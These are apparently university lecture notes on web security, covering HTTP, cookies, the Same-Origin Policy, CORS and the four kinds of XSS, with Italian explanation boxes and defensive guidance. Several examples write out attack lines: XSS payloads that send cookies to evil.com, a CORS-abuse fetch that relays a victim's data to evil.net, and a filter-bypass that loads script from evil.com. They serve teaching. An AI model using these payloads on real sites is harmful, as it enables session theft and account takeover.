---
Class: "[[Security]]"
Sem: WiSe 26/27
---
---
## Index
- [[#Web foundations|Web foundations]]
    - [[#Web foundations#HTTP|HTTP]]
    - [[#Web foundations#URLs|URLs]]
    - [[#Web foundations#Cookies|Cookies]]
        - [[#Cookies#Form-based authentication|Form-based authentication]]
        - [[#Cookies#Cookie attributes for security|Cookie attributes for security]]
    - [[#Web foundations#HTML and JavaScript|HTML and JavaScript]]
- [[#The Same-Origin Policy|The Same-Origin Policy]]
    - [[#The Same-Origin Policy#Isolating sites from each other|Isolating sites from each other]]
    - [[#The Same-Origin Policy#Same-Origin Policy (SOP)|Same-Origin Policy (SOP)]]
    - [[#The Same-Origin Policy#CORS|CORS]]
- [[#Cross-Site Scripting (XSS)|Cross-Site Scripting (XSS)]]
    - [[#Cross-Site Scripting (XSS)#Causes and vectors|Causes and vectors]]
    - [[#Cross-Site Scripting (XSS)#The four flavors of XSS|The four flavors of XSS]]
        - [[#The four flavors of XSS#Reflected server-side XSS|Reflected server-side XSS]]
        - [[#The four flavors of XSS#Persistent server-side XSS|Persistent server-side XSS]]
        - [[#The four flavors of XSS#Reflected client-side XSS|Reflected client-side XSS]]
        - [[#The four flavors of XSS#Persistent client-side XSS|Persistent client-side XSS]]
- [[#Countermeasures|Countermeasures]]
    - [[#Countermeasures#Input sanitization is hard|Input sanitization is hard]]
- [[#Web security, in a glimpse|Web security, in a glimpse]]
---
## Introduction
Big trend: software as a **web-based service** (online banking, shopping, social networks, webmail, cloud apps).

Security is a main concern:
- poorly written scripts with **inadequate input validation**
- **inadequate protection** of sensitive data
- a **huge, exposed attack surface** reachable by anyone with a browser

This lecture covers the **browser security model** and **injection into web pages** (XSS); the next one covers CSP, CSRF, SQL injection and server-side flaws (access control, SSRF).

> [!example] OWASP Top 10 (2025): what goes wrong in practice
> 
> |Rank|Category|Where in this course|
> |---|---|---|
> |A01|Broken Access Control (incl. SSRF)|L17, L21|
> |A02|Security Misconfiguration|throughout (e.g. CORS)|
> |A03|Software Supply Chain Failures|L17 (third-party JS), L25|
> |A04|Cryptographic Failures|L2–L6|
> |A05|Injection (incl. XSS, SQLi)|L16, L17|
> |A06|Insecure Design|throughout|
> |A07|Authentication Failures|L18|
> |A08–A10|Integrity, Logging, Exceptional Conditions|–|
> 
> Based on application-testing data plus a community survey (first update since 2021).

---
## Web foundations
### HTTP
**HTTP** (_Hypertext Transfer Protocol_) is the protocol of the web (and beyond).
It's **stateless**: one request, one response, then done; the server keeps no state after the connection closes.

A **request** has:
- a *request line* → method, path, protocol
- *headers*
- an optional *body*

Methods: `GET` (fetch), `POST` (submit data), `PUT`, `DELETE`, ...

A **response** has:
- a *status line* → protocol, status code, status text
- *headers*
- a *body*

Status codes: `2xx` success, `3xx` redirect, `4xx` client error, `5xx` server error

```http
GET /dir/page.html HTTP/1.1
Host: www.foo.com
Cookie: session=abc123
...

HTTP/1.1 200 OK
Content-Type: text/html
Set-Cookie: session=abc123
...
```

### URLs
Resources are identified by **locators** (_URLs_):

```
https :// www.foo.com : 443 /dir/page.html ? q=1 # sec
└─┬─┘     └────┬────┘   └┬┘ └─────┬──────┘   └┬┘   └┬┘
protocol      host     port     path       query fragment
```

- the **fragment** (after `#`) is **not sent to the server**: it stays in the browser (relevant later for [[#Reflected client-side XSS|client-side XSS]])
- **protocol**, **host** and **port** together define the **origin** (see [[#Same-Origin Policy (SOP)|SOP]])

### Cookies
HTTP has no inherent state: the server **forgets you** after each request.

**Cookies** add state:
- small pieces of text, *set by the server* (`Set-Cookie`) and *stored by the browser*
- the browser *sends them on every request* to that site

They are used for **sessions**, **preferences**, **tracking**.

> [!warning]
> By default, the browser attaches cookies **regardless of who initiated the request**: if `a.com` causes a request to `b.com`, `b.com`'s cookies may still be sent.
> 
> This is what enables **CSRF** (next lecture).

#### Form-based authentication
Log in once (`POST` the credentials), receive a **session cookie**, then **ride it** on every later request.

**Whoever holds the session cookie is the user**: cookie theft = **account takeover**.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> ```
> Browser                                   Server
>    │ POST /login  user=lea&pw=...           │
>    │───────────────────────────────────────►│ verifica credenziali
>    │ 200 OK  Set-Cookie: sid=4f2a9c         │ crea sessione sid → lea
>    │◄───────────────────────────────────────│
>    │ GET /inbox   Cookie: sid=4f2a9c        │
>    │───────────────────────────────────────►│ sid=4f2a9c? è lea
> ```
> 
> Dopo il login la password non serve più: il server riconosce l'utente **solo** dal cookie. Quindi il cookie di sessione vale quanto la password (anzi di più, perché ha già superato anche l'MFA, cf. [[Malware#Infostealers and access brokers|infostealers]]).
> 
> Per questo l'attaccante vuole il cookie, e per questo esistono gli attributi qui sotto.

#### Cookie attributes for security
```http
Set-Cookie: __Host-sid=4f2a9c; Secure; HttpOnly; SameSite=Lax; Path=/
```

- **`Secure`** → only sent over **HTTPS** (no leak to a network attacker)
- **`HttpOnly`** → **not readable from JavaScript**
    - XSS cannot simply **steal** the cookie (but can still **act as the user** inside the page)
- **`SameSite`** → is the cookie sent on **cross-site** requests? (CSRF, next lecture)
- **scope** → a cookie for `example.com` is also sent to **all its subdomains**
    - cookies are **looser than the SOP**: no port separation, and subdomains can set cookies for the parent
- **prefix `__Host-`** → the browser enforces `Secure`, no `Domain`, `Path=/` (cookie **locked to one host**)

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> Ogni attributo chiude un attacco diverso:
> 
> |Attributo|Contro chi|
> |---|---|
> |`Secure`|attaccante di rete che legge il traffico HTTP in chiaro|
> |`HttpOnly`|XSS che fa `document.cookie` e lo manda a sé|
> |`SameSite`|CSRF: un altro sito che fa partire richieste "con i tuoi cookie"|
> |`__Host-`|un sottodominio compromesso/malevolo che sovrascrive il cookie del dominio padre|
> 
> Il caso del prefisso: se `blog.example.com` è controllato dall'attaccante (o è vulnerabile), può fare `Set-Cookie: sid=...; Domain=example.com` e "piantare" un cookie suo anche su `example.com` (_cookie tossing_). Con `__Host-sid` il browser rifiuta qualsiasi cookie con quel nome che abbia un `Domain`, quindi il cookie vale solo per l'host esatto che l'ha impostato.
> 
> Valori di `SameSite`: `Strict` (mai cross-site), `Lax` (solo navigazioni top-level tipo click su link, default nei browser moderni), `None` (sempre, richiede `Secure`).

### HTML and JavaScript
**HTML** describes a page's **structure** and **appearance**:
- can embed **CSS** (style) and **JavaScript** (behavior)
- the browser parses HTML into the **DOM** (_Document Object Model_), a **tree of nodes**

**JavaScript** runs in the browser, on (almost) every page:
- can **read and modify the DOM**, make **network requests**, **read cookies**, ...
- this power is **exactly** what an attacker gains if they can inject script (**XSS**)

---
## The Same-Origin Policy
### Isolating sites from each other
Modern pages **embed content from many parties**: ads, social widgets, analytics, fonts, maps, ...

Without isolation, **any embedded script** could read your webmail or bank page, so the browser needs a rule for **what may access what**: the **Same-Origin Policy**.

### Same-Origin Policy (SOP)
The **SOP** is a security mechanism that restricts how a document or script from **one origin** can interact with a resource from **another origin**.

Two URLs share an origin **iff** their **protocol**, **host** and **port** all match (the **path does not matter**).

**Cross-origin reads** (e.g. a script reading another frame's DOM or cookies) are **blocked**. SOP is the **foundation of browser security**: most web attacks are about **bypassing it**.

> [!example] SOP quiz Which of these can `http://www.foo.com/dir/page.html` access?
> 
> |URL|Same origin?|Why|
> |---|---|---|
> |`https://www.foo.com/dir/page.html`|✗|different **protocol** (and implicitly **port**, 443 vs 80)|
> |`http://www.foo.com/dir/page2.html`|✓|only the path differs, and the path doesn't count|
> |`http://foo.com/dir/page.html`|✗|different **host** (`foo.com` ≠ `www.foo.com`)|
> |`http://www.foo.com:81/index.html`|✗|different **port**|

> [!example] SOP in action A script on `http://kittenpics.org` **cannot** read your `https://mail.google.com` session: different origin, access denied.

> [!warning] SOP mainly restricts **reading**: a page can still **send** requests (forms, images) cross-origin. It just can't read the response.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> La distinzione "leggere vs inviare" è il punto chiave per tutta la parte web:
> 
> ```html
> <!-- su evil.com -->
> <img src="https://bank.com/transfer?to=evil&amount=1000">
> ```
> 
> Il browser **manda** la richiesta a `bank.com` (con i cookie di `bank.com`, se non c'è `SameSite`!), ma `evil.com` non può **leggere** la risposta. Per rubare dati la SOP basta; per **far fare azioni** all'utente no → CSRF (prossima lezione).
> 
> E se lo script dell'attaccante riesce a girare **dentro** `bank.com`? Allora per la SOP è codice di `bank.com` e può leggere tutto → XSS (sotto).

### CORS
There's a **legitimate need** to relax the SOP: `app.example.com` reads data from `api.example.com` (different host, so different origin).

**CORS** (_Cross-Origin Resource Sharing_) → the server **opts in** to cross-origin reads via **response headers**:
- request: `Origin: https://app.example.com`
- response: `Access-Control-Allow-Origin: https://app.example.com`
- **with cookies** only if also `Access-Control-Allow-Credentials: true` (**never** together with `*`)

**Classic misconfiguration** → the server **reflects any `Origin`** and allows credentials:
- **any site** the victim visits can read the victim's data from the API: **SOP disabled**
- similar: trusting `null`, or **sloppy origin regexes** (`example.com.evil.net`)

> [!warning] CORS controls **who may read the responses**; the requests are **still sent** (→ CSRF).

> [!info] Capiamo ![[bangdesk.gif]]
> 
> Lo sviluppatore pigro vuole che "funzioni con tutti i frontend" e scrive:
> 
> ```python
> origin = request.headers["Origin"]
> response.headers["Access-Control-Allow-Origin"] = origin        # riflette qualsiasi origin
> response.headers["Access-Control-Allow-Credentials"] = "true"
> ```
> 
> Ora la vittima, loggata su `api.example.com`, visita `evil.net`, che esegue:
> 
> ```javascript
> fetch("https://api.example.com/me", { credentials: "include" })
>   .then(r => r.text())
>   .then(data => fetch("https://evil.net/log?d=" + encodeURIComponent(data)));
> ```
> 
> La richiesta parte con i cookie della vittima, il server risponde `Allow-Origin: https://evil.net` + `Allow-Credentials: true`, e il browser **lascia leggere** la risposta a `evil.net`. È esattamente ciò che la SOP doveva impedire.
> 
> Stesso problema con le regex: `^https://.*example\.com` accetta anche `https://example.com.evil.net`, un dominio che l'attaccante può registrare. La soluzione è una **allow-list esatta** di origin.

---
## Cross-Site Scripting (XSS)
**XSS** happens when **attacker-controlled input** contains **code** that the browser **interprets and executes**:
- the injected script runs **in the victim page's origin**
- so it **bypasses SOP**: it is treated as **trusted code of that site**

It's a **code-injection** vulnerability: the attacker injects markup/script into the **application's output**.

Consequences: **steal cookies/sessions**, **rewrite the page**, **keylog**, **make requests as the user**.

> [!example] Reflected XSS A page greets the user with a name taken from the URL:
> 
> - `GET /?name=Lea` → `<h1>Hello Lea</h1>`
> 
> The attacker sends `name=<script>alert(1)</script>`:
> 
> - `GET /?name=<script>alert(1)</script>`
> - the server **reflects it unescaped**: `<h1>Hello <script>alert(1)</script></h1>`
> - the browser **runs the script**
> 
> To exploit it, the attacker crafts a payload (e.g. to steal the cookie), then **tricks the victim into clicking the link**: the victim's own browser sends the request and runs the payload **in the victim's session**.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> `alert(1)` è solo la "prova" che il codice gira. Un payload reale:
> 
> ```html
> <script>
>   new Image().src = "https://evil.com/steal?c=" + document.cookie;
> </script>
> ```
> 
> Link inviato alla vittima (URL-encoded):
> 
> ```
> https://site.com/?name=%3Cscript%3Enew%20Image().src%3D...%3C%2Fscript%3E
> ```
> 
> Il dominio del link è quello **vero** (`site.com`), quindi sembra affidabile. Lo script gira nell'origin di `site.com`, legge `document.cookie` (lecito per la SOP, è "suo") e lo spedisce a `evil.com` caricando un'immagine (una richiesta cross-origin in **uscita**, che la SOP non blocca).
> 
> Con `HttpOnly` `document.cookie` non contiene il cookie di sessione, ma lo script può comunque fare richieste **dalla pagina** a nome dell'utente (cambiare email, mandare messaggi, ...). `HttpOnly` limita il danno, non risolve l'XSS.
> 
> È lo stesso schema delle injection viste nella parte di memory corruption: **dati** dell'utente che finiscono interpretati come **codice**.

### Causes and vectors
**Cause**: user-provided data ends up in the response **without encoding/filtering**, which lets the attacker inject markup that the browser executes.

Vectors are **not only `<script>` tags**:
- full script tag → `Hello <script>alert(1)</script>`
- HTML **event attributes** → `<img src=x onerror=alert(1)>`
- `javascript:` URLs, `<svg onload=...>`, style expressions, ...

There are **many encodings and vectors** (the "XSS filter evasion" zoo), so blocking `<script>` is far from enough.

### The four flavors of XSS
XSS varies along **two axes**:
- **reflected** vs **persistent** → is the payload echoed **immediately**, or **stored**?
- **server-side** vs **client-side** → does the **server** inject it, or does **JavaScript in the browser**?

| |Server-side|Client-side|
|---|---|---|
|**Reflected**|server echoes input into the page|JS writes URL data into the DOM|
|**Persistent**|payload stored in the DB, served to all|payload stored in browser storage|

#### Reflected server-side XSS
The server **echoes request data** straight back into the response:

```php
echo "Welcome " . $_GET["name"];
```

Attack sequence:
1. the attacker **probes** the server, injecting markup into parameters
2. finds a parameter **reflected unescaped**
3. crafts a payload (e.g. cookie theft) and **tricks the victim into clicking a link**
4. the victim's request carries the payload, the server reflects it, the browser runs it

Common in **search fields** and **custom 404 pages** ("`No results for _<your query>_`", "`Page _<path>_ not found`").

**No persistent change**: the victim must visit the malicious link.

#### Persistent server-side XSS
The payload is **stored on the server** (e.g. in a database), then **served to visitors**:

```php
mysql_query("INSERT INTO msgs ...");   // stored...
// ...and later echoed to every reader
```

Attack sequence:
1. inject markup that gets **stored** (e.g. a guestbook or profile field)
2. the stored entry is **served to every visitor**
3. **every user** is attacked **on every visit**, without clicking anything

> [!example] The MySpace (Samy) worm (2005)
> 
> - MySpace filtered `<script>`, `<body>`, `onclick`, ... but the attacker **found a bypass**
> - the payload **added Samy as a friend** and **copied itself** to the victim's profile
> - over **a million infections** in ~**20 hours**
> 
> A persistent XSS that self-propagates is a **worm** (cf. [[Malware#Worms and viruses|worms]]): every infected profile infects its visitors.

#### Reflected client-side XSS
The bug is in the **page's own JavaScript**, not in the server (also called _DOM-based XSS_):
- JS reads **attacker-controlled data** (often the **URL fragment**) and **writes it into the DOM**
- recall: the fragment (after `#`) **never reaches the server**, so **server-side filters can't see it**

Sequence: the attacker puts a payload in the fragment, the victim's JS reads it and injects it into the page.

**Sinks** for client-side XSS:
- `document.write`, `document.writeln`
- `element.innerHTML`
- `eval`, `setTimeout`, `setInterval` **with strings**
- in general, **any DOM API that turns a string into markup or code**

> [!info] Capiamo ![[bangdesk.gif]]
> 
> Pagina vulnerabile (il server è innocente, restituisce sempre lo stesso HTML statico):
> 
> ```html
> <div id="greet"></div>
> <script>
>   const name = decodeURIComponent(location.hash.slice(1));   // SOURCE: fragment
>   document.getElementById("greet").innerHTML = "Hello " + name;   // SINK
> </script>
> ```
> 
> Link dell'attaccante:
> 
> ```
> https://site.com/page.html#<img src=x onerror=alert(1)>
> ```
> 
> Il server riceve solo `GET /page.html` (niente fragment), quindi WAF, filtri e log lato server **non vedono nulla**. Il payload entra nel DOM direttamente nel browser.
> 
> Nota: si usa `<img onerror>` e non `<script>` perché un `<script>` inserito via `innerHTML` **non viene eseguito** dal browser, mentre gli event handler sì.
> 
> È di nuovo **taint analysis** (cf. [[Finding Bugs#Static analysis|Finding Bugs]]): source = `location.hash`, sink = `innerHTML`. La fix è usare un'API che tratta la stringa come **testo**, non come markup:
> 
> ```javascript
> document.getElementById("greet").textContent = "Hello " + name;   // safe
> ```

#### Persistent client-side XSS
Client-side technologies can **store data and code**: `localStorage`, `sessionStorage`, cookies (typically for preferences).

Attack sequence:
1. the attacker finds JS that flows attacker data **into storage** and later **reads it into a sink**
2. crafts a payload that **persists** in the victim's storage
3. the victim is affected **on every visit**, as the stored payload is retrieved and executed

**Cause**: JS can both **write to the DOM** (`document.write`, `innerHTML`) and **read persistent storage**.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> ```javascript
> // salva la preferenza presa dall'URL
> const theme = new URLSearchParams(location.search).get("theme");
> if (theme) localStorage.setItem("theme", theme);
> 
> // ...a ogni visita
> document.body.innerHTML += "<div class='" + localStorage.getItem("theme") + "'>...</div>";
> ```
> 
> Basta che la vittima apra **una volta** un link con `?theme='><img src=x onerror=...>`: il payload finisce in `localStorage` e da quel momento viene eseguito **a ogni visita**, anche aprendo il sito "pulito" dai preferiti.
> 
> A differenza del persistent server-side, colpisce **un solo utente** (lo storage è del suo browser), ma in modo persistente e invisibile al server.

> [!tldr] XSS summary
> 
> - **reflected** → the victim must **visit a malicious link**, no persistent change
>     - **server-side** → the payload **appears in the server logs**
>     - **client-side** → **not visible** in the server logs (the fragment never reaches the server)
> - **persistent** → **stored once**, **triggered repeatedly**
>     - **server-side** → **every user** affected on every visit
>     - **client-side** → **a single user** affected on every visit

---

## Countermeasures
- **use safe frameworks** → **auto-escaping templates** (React, Angular, Jinja, ...)
    - XSS reappears at the **escape hatches**: `dangerouslySetInnerHTML`, `|safe`, `innerHTML`
- **filter or encode untrusted data** when it enters or leaves the application
    - **context-aware output encoding** is the **key defense** (HTML, attribute, JS and URL contexts differ)
- if you **must accept HTML** (rich-text comments) → use a **vetted sanitizer** (e.g. **DOMPurify**), **never your own**
- **limit the damage** → `HttpOnly` session cookies
- **security testing** → search for known XSS patterns, automated scanners
- **defense in depth** → **CSP** and **Trusted Types** as further layers (next lecture)

> [!info] Capiamo ![[bangdesk.gif]]
> 
> Perché "context-aware"? Perché lo stesso dato va neutralizzato in modo diverso a seconda di **dove** finisce:
> 
> |Context|Example|What to encode|
> |---|---|---|
> |HTML body|`<p>DATA</p>`|`<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;`|
> |HTML attribute|`<input value="DATA">`|anche `"` → `&quot;` e `'` → `&#x27;`|
> |JavaScript|`<script>var x = 'DATA';</script>`|escape JS (`\'`, `\x3c`, ...)|
> |URL|`<a href="/search?q=DATA">`|percent-encoding (`%3C`, ...)|
> 
> L'HTML-escaping da solo non basta ovunque: in `<a href="DATA">` il valore `javascript:alert(1)` non contiene nessun `<`, `>` o `"`, quindi passa indenne all'escaping HTML ma esegue codice al click. Lì serve anche verificare lo **schema** dell'URL (solo `http:`/`https:`).
> 
> I framework moderni fanno l'escaping giusto in automatico; il bug torna quando lo sviluppatore lo disattiva esplicitamente (in React il nome `dangerouslySetInnerHTML` è un avvertimento voluto).

### Input sanitization is hard
**Sanitization** neutralizes dangerous characters (removes or escapes HTML tags, etc.), but **removing** unwanted input is tricky:
- suppose a filter **removes** `<script`
- input `<scr<scriptipt src=...>` → after one pass: `<script src=...>`
- the naive filter **re-creates the payload**!

**Blocklist** filtering is **fragile**: prefer **allow-listing** and **context-aware encoding**.

OWASP recommendation:
- **validate** all headers, cookies, query strings and form fields
- **encode output** for the **correct context**
- use a **well-tested library**, not hand-rolled filters

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> ```
> input:   <scr<scriptipt src=//evil.com/x.js>
>              └──┬──┘
>          il filtro rimuove questo "<script"
> output:  <script src=//evil.com/x.js>
> ```
> 
> Il filtro ha "unito" i due pezzi `<scr` e `ipt` creando proprio il tag che voleva bloccare.
> 
> Anche applicando il filtro in loop finché non cambia più nulla, resta il problema di fondo della **blocklist**: devi elencare **tutto** ciò che è pericoloso (`<script`, `onerror`, `onload`, `javascript:`, `<svg`, encoding alternativi, maiuscole/minuscole, ...) e ti basta dimenticarne **uno**.
> 
> L'**allow-list** ribalta il problema: decidi cosa è **permesso** (es. solo `<b>`, `<i>`, `<a href="https://...">`) e scarti tutto il resto. È quello che fa DOMPurify, che in più parsa l'HTML come un browser invece di cercare stringhe.

---

## Web security, in a glimpse

|Concept|Key idea|Main pitfall|
|---|---|---|
|Cookies|add state, sent **automatically**|theft = account takeover; sent cross-site (CSRF)|
|SOP|isolates origins (protocol + host + port)|restricts **reads**, not **sends**|
|CORS|server opts in to cross-origin reads|reflecting any `Origin` + credentials disables SOP|
|XSS|injected script runs **in the victim's origin**|bypasses SOP entirely|

|XSS flavor|Where's the bug|Who's hit|In server logs?|
|---|---|---|---|
|Reflected server-side|server echoes input|whoever clicks the link|yes|
|Persistent server-side|server stores + echoes input|**every** visitor|yes (at injection)|
|Reflected client-side|page JS (fragment → sink)|whoever clicks the link|no|
|Persistent client-side|page JS (storage → sink)|**one** user, on every visit|no|

Take-home messages:
- the web stack is **HTTP + cookies + URLs + HTML + JavaScript**; cookies add state and are **sent automatically**
    - protect session cookies: **`__Host-`**, **`Secure`**, **`HttpOnly`**, explicit **`SameSite`**
- the **Same-Origin Policy** isolates origins (**protocol + host + port**); most web attacks **bypass it**
    - **CORS** lets servers relax it; **reflecting arbitrary origins with credentials disables it**
- **XSS** injects script that runs **in the victim's origin**, defeating SOP
    - four flavors: **reflected/persistent × server-/client-side**
    - client-side XSS abuses **DOM sinks** (`innerHTML`, `document.write`, `eval`) and the **URL fragment**
- defenses: **context-aware output encoding**, **safe frameworks**, **vetted sanitizers**; **CSP** as defense in depth
- input filtering by **blocklist** is fragile (the `<scr<scriptipt...>` trick)